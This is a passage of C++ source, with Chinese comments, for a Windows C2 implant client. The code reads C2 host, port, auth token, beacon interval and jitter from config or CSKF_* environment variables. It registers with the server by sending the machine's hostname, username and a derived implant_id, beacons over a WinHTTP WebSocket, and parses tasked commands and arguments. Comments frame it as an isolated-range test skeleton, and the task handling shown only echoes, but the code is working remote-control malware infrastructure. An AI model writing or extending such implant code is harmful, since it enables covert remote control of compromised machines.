                if (v.type != Json::NUM || !v.is_int) fatal(3, "E_VERIFY", "config field '" + k + "' must be an integer");
                set_raw(k, std::to_string(v.i), "json");
            } else {
                ++ignored;
            }
        }
        if (ignored > 0) {
            log_event("WARN", "config.ignored_fields", 0, "ignored " + std::to_string(ignored) + " config fields not used by this card");
        }
    }

    // 4) 环境变量 CSKF_*（空值视为未设置，不覆盖已有层）
    static const char* const kEnvs[][2] = {
        {"CSKF_C2_HOST", "c2_host"},         {"CSKF_C2_PORT", "c2_port"},
        {"CSKF_URI", "uri"},                 {"CSKF_AUTH_TOKEN", "auth_token"},
        {"CSKF_SESSION_ID", "session_id"},   {"CSKF_BEACON_INTERVAL", "beacon_interval"},
        {"CSKF_JITTER", "jitter"},           {"CSKF_MAX_FRAME", "max_frame"},
        {"CSKF_FRAME_ENCODING", "frame_encoding"}, {"CSKF_PROXY_URL", "proxy_url"},
    };
    for (const auto& e : kEnvs) {
        const char* v = std::getenv(e[0]);
        if (v && *v) set_raw(e[1], v, "env");
    }

    // 5) 合并后校验
    Config cfg;
    auto raw_u32 = [&](const char* key, unsigned int lo, unsigned int hi) -> unsigned int {
        const RawVal& r = raw.at(key);
        unsigned int v = 0;
        if (!parse_u32(r.v, v)) {
            if (r.src == "env") fatal(3, "E_VERIFY", std::string("env for ") + key + " is not a decimal integer");
            fatal(1, "E_ARG", std::string("field ") + key + " is not a non-negative decimal integer");
        }
        if (v < lo || v > hi) {
            fatal(1, "E_ARG", std::string("field ") + key + " out of range [" + std::to_string(lo) + "," + std::to_string(hi) + "]");
        }
        return v;
    };

    // <C2_HOST>：去掉 IPv6 字面量两侧的方括号，只允许主机名字符与 ':'（IPv6）
    cfg.c2_host = raw.at("c2_host").v;
    if (cfg.c2_host.size() >= 2 && cfg.c2_host.front() == '[' && cfg.c2_host.back() == ']') {
        cfg.c2_host = cfg.c2_host.substr(1, cfg.c2_host.size() - 2);
    }
    if (cfg.c2_host.empty() || cfg.c2_host.size() > 253) fatal(1, "E_ARG", "c2_host must be 1-253 characters");
    for (char c : cfg.c2_host) {
        const bool ok = (c >= 'A' && c <= 'Z') || (c >= 'a' && c <= 'z') || (c >= '0' && c <= '9') || c == '.' || c == '-' || c == ':';
        if (!ok) fatal(1, "E_ARG", "c2_host contains invalid characters (no scheme, port or path)");
    }
    cfg.c2_port = static_cast<unsigned int>(raw_u32("c2_port", 1, 65535));

    // <URI>：以 / 开头，仅 [A-Za-z0-9._~/-]，不含 ? # 空格与连续 //
    cfg.uri = raw.at("uri").v;
    if (cfg.uri.empty() || cfg.uri.size() > 256 || cfg.uri[0] != '/') fatal(1, "E_ARG", "uri must start with '/' and be 1-256 chars");
    if (cfg.uri.find("//") != std::string::npos || cfg.uri.find('?') != std::string::npos || cfg.uri.find('#') != std::string::npos) {
        fatal(1, "E_ARG", "uri must not contain '?', '#' or '//'");
    }
    for (char c : cfg.uri) {
        const bool ok = (c >= 'A' && c <= 'Z') || (c >= 'a' && c <= 'z') || (c >= '0' && c <= '9') || c == '.' || c == '_' ||
                        c == '~' || c == '/' || c == '-';
        if (!ok) fatal(1, "E_ARG", "uri contains invalid characters");
    }
    cfg.ws_path = cfg.uri;
    if (cfg.ws_path.size() > 1 && cfg.ws_path.back() == '/') cfg.ws_path.pop_back();
    cfg.ws_path += "/ws";

    // <AUTH_TOKEN>：16–256 字符，仅 [A-Za-z0-9._~-]；不打印原文
    cfg.auth_token = raw.at("auth_token").v;
    if (cfg.auth_token.size() < 16 || cfg.auth_token.size() > 256) {
        fatal(1, "E_ARG", "auth_token missing or length not in 16-256 (inject via CSKF_AUTH_TOKEN or config auth_token)");
    }
    for (char c : cfg.auth_token) {
        const bool ok = (c >= 'A' && c <= 'Z') || (c >= 'a' && c <= 'z') || (c >= '0' && c <= '9') || c == '.' || c == '_' ||
                        c == '~' || c == '-';
        if (!ok) fatal(1, "E_ARG", "auth_token contains characters outside [A-Za-z0-9._~-]");
    }

    // <SESSION_ID>：16 位小写十六进制或空串；注册成功后改用服务端返回的 sid
    cfg.session_id = raw.at("session_id").v;
    if (!cfg.session_id.empty() && !is_hex16(cfg.session_id)) fatal(1, "E_ARG", "session_id must be 16 lowercase hex chars or empty");

    cfg.beacon_interval = static_cast<unsigned int>(raw_u32("beacon_interval", 1, 86400));
    {
        const RawVal& r = raw.at("jitter");
        int v = 0;
        if (!parse_i32(r.v, v)) {
            if (r.src == "env") fatal(3, "E_VERIFY", "env for jitter is not a decimal integer");
            fatal(1, "E_ARG", "field jitter is not a decimal integer");
        }
        if (v < 0 || v > 90) fatal(1, "E_ARG", "jitter out of range [0,90]");
        cfg.jitter = v;
    }
    cfg.max_frame = static_cast<unsigned int>(raw_u32("max_frame", 1024, 4194304));

    // <FRAME_ENCODING>：WebSocket 发送侧编码选择；接收侧按帧类型自动识别，不受此值限制
    cfg.frame_encoding = raw.at("frame_encoding").v;
    if (cfg.frame_encoding != "json" && cfg.frame_encoding != "length-prefix") {
        fatal(1, "E_ARG", "frame_encoding must be 'json' or 'length-prefix'");
    }

    // <PROXY_URL>：空串=系统代理；显式值只支持 http://host[:port]（WinHTTP 不支持 SOCKS 代理）
    cfg.proxy_url = raw.at("proxy_url").v;
    if (!cfg.proxy_url.empty()) {
        const std::string low = lower_ascii(cfg.proxy_url);
        if (low.rfind("socks5://", 0) == 0 || low.rfind("socks5h://", 0) == 0) {
            fatal(1, "E_ARG", "proxy_url: WinHTTP does not support SOCKS proxies; use an http:// proxy");
        }
        if (low.rfind("https://", 0) == 0) {
            fatal(1, "E_ARG", "proxy_url: WinHTTP named proxy must be http://host:port (CONNECT tunnel still protects TLS to C2)");
        }
        if (low.rfind("http://", 0) != 0) fatal(1, "E_ARG", "proxy_url: only http:// scheme is supported");
        std::string rest = cfg.proxy_url.substr(7);
        if (rest.empty() || rest.size() > 512 || rest.find('@') != std::string::npos || rest.find('/') != std::string::npos ||
            rest.find('?') != std::string::npos || rest.find('#') != std::string::npos) {
            fatal(1, "E_ARG", "proxy_url: expected http://host:port without userinfo or path");
        }
        std::string phost;
        std::string pport_s;
        if (rest.front() == '[') {
            const size_t rb = rest.find(']');
            if (rb == std::string::npos) fatal(1, "E_ARG", "proxy_url: unterminated IPv6 literal");
            phost = rest.substr(1, rb - 1);
            if (rb + 1 < rest.size()) {
                if (rest[rb + 1] != ':') fatal(1, "E_ARG", "proxy_url: invalid port separator");
                pport_s = rest.substr(rb + 2);
            }
        } else {
            const size_t cpos = rest.rfind(':');
            if (cpos != std::string::npos) {
                if (rest.find(':') != cpos) fatal(1, "E_ARG", "proxy_url: IPv6 proxy host must be enclosed in [ ]");
                phost = rest.substr(0, cpos);
                pport_s = rest.substr(cpos + 1);
            } else {
                phost = rest;
            }
        }
        unsigned int pport = 80;
        if (!pport_s.empty() && (!parse_u32(pport_s, pport) || pport < 1 || pport > 65535)) {
            fatal(1, "E_ARG", "proxy_url: proxy port must be 1-65535");
        }
        if (phost.empty() || phost.size() > 253) fatal(1, "E_ARG", "proxy_url: invalid proxy host");
        for (char c : phost) {
            const bool ok = (c >= 'A' && c <= 'Z') || (c >= 'a' && c <= 'z') || (c >= '0' && c <= '9') || c == '.' || c == '-' || c == ':';
            if (!ok) fatal(1, "E_ARG", "proxy_url: proxy host contains invalid characters");
        }
        cfg.proxy_display = phost + ":" + std::to_string(pport);
        cfg.proxy_w = utf8_to_wide(cfg.proxy_display);
        cfg.explicit_proxy = true;
    }

    // 非占位符的自检选项
    cfg.auth_mode = extra["auth_mode"];
    if (cfg.auth_mode != "header" && cfg.auth_mode != "first-frame") fatal(1, "E_ARG", "--auth-mode must be header or first-frame");
    {
        int v = 0;
        if (!parse_i32(extra["max_beacons"], v) || v < 0) fatal(1, "E_ARG", "--max-beacons must be a non-negative integer");
        cfg.max_beacons = v;
        if (!parse_i32(extra["recv_wait_ms"], v) || v < 100 || v > 60000) fatal(1, "E_ARG", "--recv-wait-ms must be in 100..60000");
        cfg.recv_wait_ms = v;
    }
    if (extra.count("no_proxy")) cfg.no_proxy = true;
    return cfg;
}

// ---------------------------------------------------------------------------
// 六、D03 信封解析与构建（rc 0–4 分类与错误短码表来自 D02 第 5 节）
// ---------------------------------------------------------------------------
struct ErrInfo {
    int rc = 0;
    std::string code;
    std::string why;
};

int short_code_rc(const std::string& code) {
    if (code == "E_OK") return 0;
    if (code == "E_ARG" || code == "E_NOT_FOUND") return 1;
    if (code == "E_NET" || code == "E_TIMEOUT" || code == "E_RATE_LIMIT" || code == "E_INTERNAL") return 2;
    if (code == "E_VERIFY" || code == "E_FRAME" || code == "E_JSON" || code == "E_VERSION" || code == "E_TYPE" || code == "E_FRAG") return 3;
    if (code == "E_PERM" || code == "E_AUTH") return 4;
    return -1;
}

struct Envelope {
    Json root;
    std::string type;
    std::string sid;
    std::string tid;
    std::string enc;
    std::string err;
    int rc = 0;
    int seq = 0;
    int total = 0;
    long long ts = 0;
    const Json* data = nullptr;
};

// 按 D03 第 3、6 节的顺序校验并提取信封字段；失败时返回对应短码与 rc 分类。
bool parse_envelope(const std::string& payload, Envelope& e, ErrInfo& ei) {
    auto fail = [&](int rc, const char* code, const std::string& why) {
        ei.rc = rc;
        ei.code = code;
        ei.why = why;
        return false;
    };
    if (!parse_json_object_strict(payload, e.root, ei.why)) return fail(3, "E_JSON", ei.why);
    const Json* jv = e.root.find("v");
    if (!jv || jv->type != Json::NUM || !jv->is_int || jv->i != 1) return fail(3, "E_VERSION", "v missing or not 1");
    const Json* jt = e.root.find("type");
    if (!jt || jt->type != Json::STR) return fail(3, "E_TYPE", "type missing or not a string");
    e.type = jt->s;
    if (e.type != "beacon" && e.type != "task" && e.type != "result" && e.type != "ack" && e.type != "error") {
        return fail(3, "E_TYPE", "unknown envelope type");
    }
    const Json* jsid = e.root.find("sid");
    if (!jsid || jsid->type != Json::STR) return fail(1, "E_ARG", "sid missing or not a string");
    e.sid = jsid->s;
    if (!e.sid.empty() && !is_hex16(e.sid)) return fail(1, "E_ARG", "sid is not 16 lowercase hex chars");
    if (e.sid.empty() && e.type != "error") return fail(1, "E_ARG", "empty sid is only allowed in error envelopes");
    const Json* jtid = e.root.find("tid");
    if (!jtid || jtid->type != Json::STR) return fail(1, "E_ARG", "tid missing or not a string");
    e.tid = jtid->s;
    if (!e.tid.empty() && !is_hex16(e.tid)) return fail(1, "E_ARG", "tid is not 16 lowercase hex chars");
    if (e.tid.empty() && (e.type == "task" || e.type == "result")) return fail(1, "E_ARG", "task/result requires non-empty tid");
    const Json* jseq = e.root.find("seq");
    const Json* jtot = e.root.find("total");
    if (!jseq || jseq->type != Json::NUM || !jseq->is_int || !jtot || jtot->type != Json::NUM || !jtot->is_int) {
        return fail(3, "E_FRAG", "seq/total missing or not integers");
    }
    if (jtot->i < 1 || jtot->i > 1024) return fail(3, "E_FRAG", "total out of range 1..1024");
    if (jseq->i < 0 || jseq->i >= jtot->i) return fail(3, "E_FRAG", "seq out of range 0..total-1");
    e.seq = static_cast<int>(jseq->i);
    e.total = static_cast<int>(jtot->i);
    const Json* jenc = e.root.find("enc");
    if (!jenc || jenc->type != Json::STR) return fail(1, "E_ARG", "enc missing or not a string");
    e.enc = jenc->s;
    if (e.enc != "utf8" && e.enc != "json" && e.enc != "b64") return fail(1, "E_ARG", "unsupported enc");
    if (e.enc == "json" && e.total > 1) return fail(3, "E_FRAG", "enc=json cannot be fragmented");
    const Json* jdata = e.root.find("data");
    if (!jdata) return fail(1, "E_ARG", "data missing");
    if ((e.enc == "utf8" || e.enc == "b64") && jdata->type != Json::STR) return fail(1, "E_ARG", "data type does not match enc");
    e.data = jdata;
    const Json* jts = e.root.find("ts");
    if (!jts || jts->type != Json::NUM || !jts->is_int || jts->i < 0) return fail(1, "E_ARG", "ts missing or invalid");
    e.ts = jts->i;
    if (e.type == "result" || e.type == "error") {
        const Json* jrc = e.root.find("rc");
        const Json* jerr = e.root.find("err");
        if (!jrc || jrc->type != Json::NUM || !jrc->is_int || jrc->i < 0 || jrc->i > 4) return fail(1, "E_ARG", "rc missing or not in 0..4");
        if (!jerr || jerr->type != Json::STR) return fail(1, "E_ARG", "err missing or not a string");
        const int cat = short_code_rc(jerr->s);
        if (cat < 0) return fail(1, "E_ARG", "unknown err short code");
        if (cat != static_cast<int>(jrc->i)) return fail(1, "E_ARG", "rc and err category mismatch");
        if (e.type == "result") {
            if (jrc->i == 0 && jerr->s != "E_OK") return fail(1, "E_ARG", "successful result requires E_OK");
            if (jrc->i != 0 && jerr->s == "E_OK") return fail(1, "E_ARG", "failed result cannot use E_OK");
        } else {
            if (jerr->s == "E_OK") return fail(1, "E_ARG", "error envelope cannot use E_OK");
            if (jdata->type != Json::STR) return fail(1, "E_ARG", "error data must be a string");
        }
        e.rc = static_cast<int>(jrc->i);
        e.err = jerr->s;
    }
    return true;
}

std::string build_error_envelope(const Config& cfg, const std::string& tid, const std::string& code, int rc,
                                 const std::string& text) {
    Json o = Json::make_obj();
    o.set("v", Json::make_int(1));
    o.set("type", Json::make_str("error"));
    o.set("sid", Json::make_str(cfg.session_id));
    o.set("tid", Json::make_str(tid));
    o.set("seq", Json::make_int(0));
    o.set("total", Json::make_int(1));
    o.set("enc", Json::make_str("utf8"));
    o.set("ts", Json::make_int(unix_now_ms()));
    o.set("rc", Json::make_int(rc));
    o.set("err", Json::make_str(code));
    o.set("data", Json::make_str(text));
    return dump_json_str(o);
}

// beacon 信封（D03 §7.1）：enc=json，data 含 status、load 与可选 last_rc。
std::string build_beacon_envelope(const Config& cfg, bool have_last_rc, int last_rc) {
    Json d = Json::make_obj();
    d.set("status", Json::make_str("idle"));
    d.set("load", Json::make_int(0));
    if (have_last_rc) d.set("last_rc", Json::make_int(last_rc));
    Json o = Json::make_obj();
    o.set("v", Json::make_int(1));
    o.set("type", Json::make_str("beacon"));
    o.set("sid", Json::make_str(cfg.session_id));
    o.set("tid", Json::make_str(""));
    o.set("seq", Json::make_int(0));
    o.set("total", Json::make_int(1));
    o.set("enc", Json::make_str("json"));
    o.set("ts", Json::make_int(unix_now_ms()));
    o.set("data", std::move(d));
    return dump_json_str(o);
}

// result 信封（D03 §7.3）：本卡的 echo 骨架输出为小文本，固定 seq=0、total=1、enc=utf8。
std::string build_result_envelope(const Config& cfg, const std::string& tid, int rc, const std::string& err,
                                  const std::string& output) {
    Json o = Json::make_obj();
    o.set("v", Json::make_int(1));
    o.set("type", Json::make_str("result"));
    o.set("sid", Json::make_str(cfg.session_id));
    o.set("tid", Json::make_str(tid));
    o.set("seq", Json::make_int(0));
    o.set("total", Json::make_int(1));
    o.set("enc", Json::make_str("utf8"));
    o.set("ts", Json::make_int(unix_now_ms()));
    o.set("rc", Json::make_int(rc));
    o.set("err", Json::make_str(err));
    o.set("data", Json::make_str(output));
    return dump_json_str(o);
}

struct TaskSpec {
    std::string command;
    std::vector<std::string> args;
    int timeout_s = 30;
};

bool parse_task_object(const Json& t, TaskSpec& ts, std::string& why) {
    const Json* jcmd = t.find("command");
    if (!jcmd || jcmd->type != Json::STR || jcmd->s.empty() || jcmd->s.size() > 128) {
        why = "command missing, empty or longer than 128 bytes";
        return false;
    }
    ts.command = jcmd->s;
    const Json* jargs = t.find("args");
    if (jargs) {
        if (jargs->type != Json::ARR) {
            why = "args is not an array";
            return false;
        }
        if (jargs->arr.size() > 32) {
            why = "args has more than 32 items";
            return false;
        }
        for (const Json& a : jargs->arr) {
            if (a.type != Json::STR || a.s.size() > 512) {
                why = "args item is not a string or longer than 512 bytes";
                return false;
            }
            ts.args.push_back(a.s);
        }
    }
    const Json* jto = t.find("timeout_s");
    if (jto) {
        if (jto->type != Json::NUM || !jto->is_int || jto->i < 1 || jto->i > 3600) {
            why = "timeout_s must be an integer in 1..3600";
            return false;
        }
        ts.timeout_s = static_cast<int>(jto->i);
    }
    return true;
}

// ---------------------------------------------------------------------------
// 七、主机名 / 用户名与 implant_id（用于 register 对象；仅为隔离靶场自检）
// ---------------------------------------------------------------------------
std::string sanitize_id(const std::string& in, size_t max_len) {
    std::string out;
    for (unsigned char c : in) {
        if (out.size() >= max_len) break;
        const bool ok = (c >= 'A' && c <= 'Z') || (c >= 'a' && c <= 'z') || (c >= '0' && c <= '9') || c == '.' || c == '-' || c == '_';
        out.push_back(ok ? static_cast<char>(c) : '_');
    }
    if (out.empty()) out = "lab";
    return out;
}

std::string get_hostname() {
    wchar_t buf[256];
    DWORD n = 256;
    if (!GetComputerNameW(buf, &n)) return std::string("lab-win");
    return sanitize_id(wide_to_utf8(std::wstring(buf, n)), 64);
}

std::string get_username() {
    wchar_t buf[256];
    DWORD n = 256;
    if (!GetUserNameW(buf, &n)) return std::string("labuser");
    if (n > 0) --n;  // GetUserNameW 返回的长度包含结尾 NUL
    return sanitize_id(wide_to_utf8(std::wstring(buf, n)), 64);
}

std::string make_implant_id(const std::string& hostname, const std::string& username) {
    unsigned long long h = 1469598103934665603ULL;  // FNV-1a 64：同一靶机重启后复用同一 implant_id / sid
    const std::string seed = hostname + "|" + username;
    for (unsigned char c : seed) {
        h ^= c;
        h *= 1099511628211ULL;
    }
    char buf[40];
    std::snprintf(buf, sizeof(buf), "imp-%016llx", h);
    return std::string(buf);
}

// register 独立 JSON 对象（D04 §3.1 / §10.2），不是 D03 信封。
// 握手已带 Authorization 时可省略 token；首帧鉴权模式必须带 "token":"<AUTH_TOKEN>"。
std::string build_register_json(const Config& cfg) {
    const std::string hostname = get_hostname();
    const std::string username = get_username();
    Json o = Json::make_obj();
    o.set("v", Json::make_int(1));
    o.set("implant_id", Json::make_str(make_implant_id(hostname, username)));
    o.set("hostname", Json::make_str(hostname));
    o.set("username", Json::make_str(username));
    o.set("os", Json::make_str("windows"));
#ifdef _WIN64
    o.set("arch", Json::make_str("x64"));
#else
    o.set("arch", Json::make_str("x86"));
#endif
    o.set("pid", Json::make_int(static_cast<long long>(GetCurrentProcessId())));
    o.set("interval", Json::make_int(static_cast<long long>(cfg.beacon_interval)));
    o.set("jitter", Json::make_int(static_cast<long long>(cfg.jitter)));
    if (cfg.auth_mode == "first-frame") o.set("token", Json::make_str(cfg.auth_token));
    return dump_json_str(o);
}

// 校验 register 响应并采用服务端回显的生效参数（D04 §3.2 / §10.2）。
bool apply_register_response(const Json& j, Config& cfg, std::atomic<uint32_t>& rx_limit, std::string& why) {
    const Json* jv = j.find("v");
    if (!jv || jv->type != Json::NUM || !jv->is_int || jv->i != 1) {
        why = "register response v must be 1";
        return false;
    }
    const Json* jsid = j.find("sid");
    if (!jsid || jsid->type != Json::STR || !is_hex16(jsid->s)) {
        why = "register response sid is not 16 lowercase hex chars";
        return false;
    }
    auto req_int = [&](const char* key, long long lo, long long hi, long long& out) -> bool {
        const Json* x = j.find(key);
        if (!x || x->type != Json::NUM || !x->is_int) {
            why = std::string("register response missing integer ") + key;
            return false;
        }
        if (x->i < lo || x->i > hi) {
            why = std::string("register response ") + key + " out of range";
            return false;
        }
        out = x->i;
        return true;
    };
    long long interval = 0, jitter = 0, max_frame = 0, server_ts = 0, lease_seconds = 0;
    if (!req_int("interval", 1, 86400, interval)) return false;
    if (!req_int("jitter", 0, 90, jitter)) return false;
    if (!req_int("max_frame", 1024, 4194304, max_frame)) return false;
    if (!req_int("server_ts", 0, 9007199254740991LL, server_ts)) return false;
    if (!req_int("lease_seconds", 1, 3600, lease_seconds)) return false;
    (void)server_ts;     // 仅校验存在与范围，不据此校时
    (void)lease_seconds; // 任务租约由服务端管理，本卡只记录
    // 注册成功后所有信封的 sid 以服务端签发为准；配置里的 <SESSION_ID> 只是初始/预期值
    cfg.session_id = jsid->s;
    cfg.beacon_interval = static_cast<unsigned int>(interval);
    cfg.jitter = static_cast<int>(jitter);
    cfg.max_frame = static_cast<unsigned int>(max_frame);
    rx_limit.store(cfg.max_frame);  // 接收线程的消息上限随之更新
    return true;
}

// ---------------------------------------------------------------------------
// 八、WinHTTP WebSocket 辅助：发送、关闭码映射、接收线程
// ---------------------------------------------------------------------------
struct SendOut {
    bool ok = false;
    DWORD winerr = 0;
    size_t wire_bytes = 0;
};

// 发送一条完整 WebSocket 消息。注意 WinHttpWebSocketSend 返回 DWORD（NO_ERROR=0 成功），不是 BOOL。
// 文本消息用 UTF8_MESSAGE_BUFFER_TYPE（opcode 0x1，FIN=1）；二进制消息用 BINARY_MESSAGE_BUFFER_TYPE
// （opcode 0x2，FIN=1）。掩码由 WinHTTP 栈按 RFC 6455 §5.1 自动完成，客户端无需手写掩码键。
DWORD ws_send_message(HINTERNET ws, bool text, const void* data, size_t len) {
    if (len > 0xFFFFFFFFull) return ERROR_INVALID_PARAMETER;
    PVOID pv = (len == 0) ? nullptr : const_cast<void*>(data);
    return WinHttpWebSocketSend(ws, text ? WINHTTP_WEB_SOCKET_UTF8_MESSAGE_BUFFER_TYPE
                                         : WINHTTP_WEB_SOCKET_BINARY_MESSAGE_BUFFER_TYPE,
                                pv, static_cast<DWORD>(len));
}

// 按 <FRAME_ENCODING> 发送一条 D03 信封：
//   json          -> 文本帧，载荷就是信封 UTF-8 JSON（D03 §4.3 方案 A）
//   length-prefix -> 二进制帧，载荷是 4 字节大端长度 N + N 字节信封 JSON（D03 §2 / §4.2 方案 B）
SendOut send_envelope(HINTERNET ws, const Config& cfg, const std::string& env_json) {
    SendOut r;
    if (cfg.frame_encoding == "length-prefix") {
        const uint32_t n = static_cast<uint32_t>(env_json.size());
        std::string wire(4, '\0');
        wire[0] = static_cast<char>((n >> 24) & 0xFF);
        wire[1] = static_cast<char>((n >> 16) & 0xFF);
        wire[2] = static_cast<char>((n >> 8) & 0xFF);
        wire[3] = static_cast<char>(n & 0xFF);
        wire.append(env_json);
        r.wire_bytes = wire.size();
        r.winerr = ws_send_message(ws, false, wire.data(), wire.size());
    } else {
        r.wire_bytes = env_json.size();
        r.winerr = ws_send_message(ws, true, env_json.data(), env_json.size());
    }
    r.ok = (r.winerr == NO_ERROR);
    return r;
}

struct RxState {
    std::mutex m;
    std::condition_variable cv;
    std::deque<std::string> text;                 // 完整文本消息（每条应为一条信封 JSON）
    std::deque<std::vector<unsigned char>> bin;   // 完整二进制消息（长度前缀帧流，可能含半帧或多帧）
    bool done = false;                            // 接收循环已结束
    bool peer_close = false;                      // 收到对端 Close 帧
    bool overflow = false;                        // 本地因消息超限/协议错误主动 Close
    USHORT overflow_code = 0;
    uint16_t close_code = 0;
    std::string close_reason;
    DWORD winerr = 0;                             // WinHttpWebSocketReceive 返回的非 NO_ERROR 错误码
    unsigned long long messages = 0;
    unsigned long long rx_bytes = 0;
};

struct Incoming {
    bool is_text = true;
    std::string payload;
};

// 接收线程：同步 WinHttpWebSocketReceive 阻塞等待；按 WINHTTP_WEB_SOCKET_BUFFER_TYPE 判断分片/消息/关闭。
// 信号量语义：FRAGMENT 类型表示消息未完，MESSAGE 类型表示整条消息或消息的最后一段。
void ws_receiver(HINTERNET ws, std::atomic<uint32_t>* max_frame, RxState* st) {
    std::vector<unsigned char> buf(kRxChunk);
    std::string cur;
    bool cur_text = false;
    bool partial = false;
    for (;;) {
        DWORD n = 0;
        WINHTTP_WEB_SOCKET_BUFFER_TYPE bt = WINHTTP_WEB_SOCKET_BINARY_MESSAGE_BUFFER_TYPE;
        const DWORD e = WinHttpWebSocketReceive(ws, buf.data(), static_cast<DWORD>(buf.size()), &n, &bt);
        if (e != NO_ERROR) {
            // 例如 ERROR_WINHTTP_OPERATION_CANCELLED（本地 Close 取消了挂起的 Receive）或连接重置
            std::lock_guard<std::mutex> lk(st->m);
            st->done = true;
            st->winerr = e;
            st->cv.notify_all();
            return;
        }
        if (bt == WINHTTP_WEB_SOCKET_CLOSE_BUFFER_TYPE) {
            // 收到 Close 帧：此时读取关闭状态与原因（仅允许在收到 Close 帧或 Close 成功后调用）
            USHORT status = 0;
            char reason[124];
            std::memset(reason, 0, sizeof(reason));
            DWORD consumed = 0;
            const DWORD q = WinHttpWebSocketQueryCloseStatus(ws, &status, reason, sizeof(reason), &consumed);
            std::lock_guard<std::mutex> lk(st->m);
            st->peer_close = true;
            st->done = true;
            if (q == NO_ERROR) {
                st->close_code = status;
                st->close_reason.assign(reason, consumed <= sizeof(reason) ? consumed : sizeof(reason));
            }
            st->cv.notify_all();
            return;
        }
        const bool is_text = (bt == WINHTTP_WEB_SOCKET_UTF8_MESSAGE_BUFFER_TYPE || bt == WINHTTP_WEB_SOCKET_UTF8_FRAGMENT_BUFFER_TYPE);
        const bool is_last = (bt == WINHTTP_WEB_SOCKET_UTF8_MESSAGE_BUFFER_TYPE || bt == WINHTTP_WEB_SOCKET_BINARY_MESSAGE_BUFFER_TYPE);
        if (partial && is_text != cur_text) {
            // 同一消息内文本/二进制类型混杂：按协议错误以 1002 主动关闭
            WinHttpWebSocketClose(ws, WINHTTP_WEB_SOCKET_PROTOCOL_ERROR_CLOSE_STATUS, nullptr, 0);
            std::lock_guard<std::mutex> lk(st->m);
            st->done = true;
            st->overflow = true;
            st->overflow_code = WINHTTP_WEB_SOCKET_PROTOCOL_ERROR_CLOSE_STATUS;
            st->cv.notify_all();
            return;
        }
        if (!partial) {
            cur.clear();
            cur_text = is_text;
            partial = true;
        }
        // 单条消息上限：文本 ≤ <MAX_FRAME>；二进制含 4 字节长度前缀，放宽为 <MAX_FRAME> + 4。
        const size_t limit = static_cast<size_t>(max_frame->load()) + (cur_text ? 0u : 4u);
        if (cur.size() + static_cast<size_t>(n) > limit) {
            // 超过上限：以 1009（WINHTTP_WEB_SOCKET_MESSAGE_TOO_BIG_CLOSE_STATUS）关闭并让主线程记 E_FRAME
            WinHttpWebSocketClose(ws, WINHTTP_WEB_SOCKET_MESSAGE_TOO_BIG_CLOSE_STATUS, nullptr, 0);
            std::lock_guard<std::mutex> lk(st->m);
            st->done = true;
            st->overflow = true;
            st->overflow_code = WINHTTP_WEB_SOCKET_MESSAGE_TOO_BIG_CLOSE_STATUS;
            st->cv.notify_all();
            return;
        }
        cur.append(reinterpret_cast<const char*>(buf.data()), n);
        if (is_last) {
            std::lock_guard<std::mutex> lk(st->m);
            if (cur_text) {
                st->text.push_back(cur);
            } else {
                st->bin.emplace_back(cur.begin(), cur.end());
            }
            st->messages += 1;
            st->rx_bytes += cur.size();
            st->cv.notify_all();
            partial = false;
            cur.clear();
        }
    }
}

enum class WaitR { Msg, Timeout, Ended, Stop };

// 主线程等待下一条完整消息：截止时间前无消息且连接仍存活则返回 Timeout（本轮无任务）。
WaitR wait_incoming(RxState& st, std::chrono::steady_clock::time_point deadline, Incoming& out) {
    std::unique_lock<std::mutex> lk(st.m);
    for (;;) {
        if (!st.text.empty()) {
            out.is_text = true;
            out.payload = std::move(st.text.front());
            st.text.pop_front();
            return WaitR::Msg;
        }
        if (!st.bin.empty()) {
            out.is_text = false;
            out.payload.assign(st.bin.front().begin(), st.bin.front().end());
            st.bin.pop_front();
            return WaitR::Msg;
        }
        if (st.done) return WaitR::Ended;
        if (g_stop) return WaitR::Stop;
        const auto now = now_steady();
        if (now >= deadline) return WaitR::Timeout;
        // 200ms 分片等待，保证 Ctrl+C 后尽快退出
        st.cv.wait_until(lk, std::min(deadline, now + std::chrono::milliseconds(200)));
    }
}

// 关闭码映射：按 D04 §10.2 关闭码表与 RFC 6455 §7.4.1 语义决定日志级别、rc 分类与是否重连。
struct CloseMapping {
    int rc;
    const char* code;
    const char* level;
    const char* msg;
    int exit_code;
    bool fatal;
};

CloseMapping map_close_code(USHORT code) {
    switch (code) {
        case WINHTTP_WEB_SOCKET_SUCCESS_CLOSE_STATUS:  // 1000 正常关闭
            return {0, "E_OK", "INFO", "normal closure (1000)", 2, false};
        case WINHTTP_WEB_SOCKET_ENDPOINT_TERMINATED_CLOSE_STATUS:  // 1001 对端离开
            return {2, "E_NET", "WARN", "endpoint terminated (1001)", 2, false};
        case WINHTTP_WEB_SOCKET_PROTOCOL_ERROR_CLOSE_STATUS:  // 1002 协议错误
            return {3, "E_FRAME", "ERROR", "protocol error (1002)", 3, false};
        case WINHTTP_WEB_SOCKET_INVALID_DATA_TYPE_CLOSE_STATUS:  // 1003 不支持的数据类型
            return {3, "E_TYPE", "ERROR", "unsupported data (1003)", 3, false};
        case WINHTTP_WEB_SOCKET_EMPTY_CLOSE_STATUS:  // 1005 关闭帧里没有状态码
            return {2, "E_NET", "WARN", "close frame without status (1005)", 2, false};
        case WINHTTP_WEB_SOCKET_ABORTED_CLOSE_STATUS:  // 1006 异常断开（仅本端观察值）
            return {2, "E_NET", "WARN", "abnormal closure (1006)", 2, false};
        case WINHTTP_WEB_SOCKET_INVALID_PAYLOAD_CLOSE_STATUS:  // 1007 文本载荷非法 UTF-8 等
            return {3, "E_JSON", "ERROR", "invalid payload data (1007)", 3, false};
        case WINHTTP_WEB_SOCKET_POLICY_VIOLATION_CLOSE_STATUS:  // 1008 首帧 register 失败/令牌无效/权限不足
            return {4, "E_AUTH", "ERROR", "policy violation (1008)", 4, true};
        case WINHTTP_WEB_SOCKET_MESSAGE_TOO_BIG_CLOSE_STATUS:  // 1009 消息超过 <MAX_FRAME>
            return {3, "E_FRAME", "ERROR", "message too big (1009)", 3, false};
        case WINHTTP_WEB_SOCKET_SERVER_ERROR_CLOSE_STATUS:  // 1011 服务端内部错误
            return {2, "E_INTERNAL", "WARN", "server internal error (1011)", 2, false};
        case WINHTTP_WEB_SOCKET_SECURE_HANDSHAKE_ERROR_CLOSE_STATUS:  // 1015 TLS 握手失败（仅本端观察值）
            return {3, "E_VERIFY", "ERROR", "TLS handshake failure (1015)", 3, false};
        default:
            return {2, "E_NET", "WARN", "unexpected close code", 2, false};
    }
}

// ---------------------------------------------------------------------------
// 九、一次连接的生命周期：升级、register、beacon 循环、关闭
// ---------------------------------------------------------------------------
struct Conn {
    HINTERNET hConnect = nullptr;
